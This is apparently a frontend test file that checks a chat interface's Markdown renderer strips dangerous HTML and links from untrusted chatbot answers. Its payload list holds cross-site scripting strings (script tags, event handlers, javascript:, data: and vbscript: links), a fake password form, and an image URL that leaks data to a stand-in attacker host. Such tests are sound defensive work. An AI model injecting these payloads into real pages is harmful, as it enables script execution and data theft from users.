import { render } from '@testing-library/react'
import { describe, expect, it } from 'vitest'

import { Markdown, SafeLink } from './Markdown'

/** FE-01 (docs/SECURITY.md): jawaban chatbot adalah teks tidak tepercaya. */
const PAYLOADS: [string, string][] = [
  ['script', '<script>alert(1)</script>'],
  ['img onerror', '<img src=x onerror=alert(1)>'],
  ['svg onload', '<svg onload=alert(1)></svg>'],
  ['iframe', '<iframe src="https://jahat.example"></iframe>'],
  ['form palsu', '<form action="https://jahat.example"><input name="password"></form>'],
  ['HTML di dalam teks', 'halo <a href="javascript:alert(1)">klik</a> dan <b onmouseover=alert(1)>ini</b>'],
  ['link javascript', '[klik](javascript:alert(1))'],
  ['link JavaScript huruf campur', '[klik](JaVaScRiPt:alert(1))'],
  ['link javascript ber-entity', '[klik](&#106;avascript:alert(1))'],
  ['link data', '[klik](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)'],
  ['link vbscript', '[klik](vbscript:msgbox(1))'],
  ['autolink javascript', '<javascript:alert(1)>'],
  ['link referensi', '[klik][x]\n\n[x]: javascript:alert(1)'],
  ['link relatif protokol', '[klik](//jahat.example)'],
  ['gambar pencuri data', '![x](https://jahat.example/p.png?data=rahasia)'],
  ['gambar referensi', '![x][y]\n\n[y]: https://jahat.example/p.png'],
  ['gambar di dalam link', '[![x](https://jahat.example/p.png)](javascript:alert(1))'],
]

const FORBIDDEN = 'script, img, svg, iframe, form, input, b, style, object, embed'

describe('FE-01: payload di jawaban chatbot', () => {
  it.each(PAYLOADS)('%s tidak dieksekusi atau dimuat', (_name, payload) => {
    const { container } = render(<Markdown text={payload} />)
    expect(container.querySelector(FORBIDDEN)).toBeNull()
    for (const a of container.querySelectorAll('a')) expect(a.getAttribute('href')).toMatch(/^https:\/\//)
    for (const el of container.querySelectorAll('*')) {
      expect([...el.attributes].filter((attr) => attr.name.startsWith('on'))).toEqual([])
    }
  })

  it('link https tetap bisa diklik dengan rel yang aman', () => {
    const { container } = render(<SafeLink url="https://contoh.example">x</SafeLink>)
    expect(container.querySelector('a')).toHaveAttribute('rel', 'noopener noreferrer')
  })
})
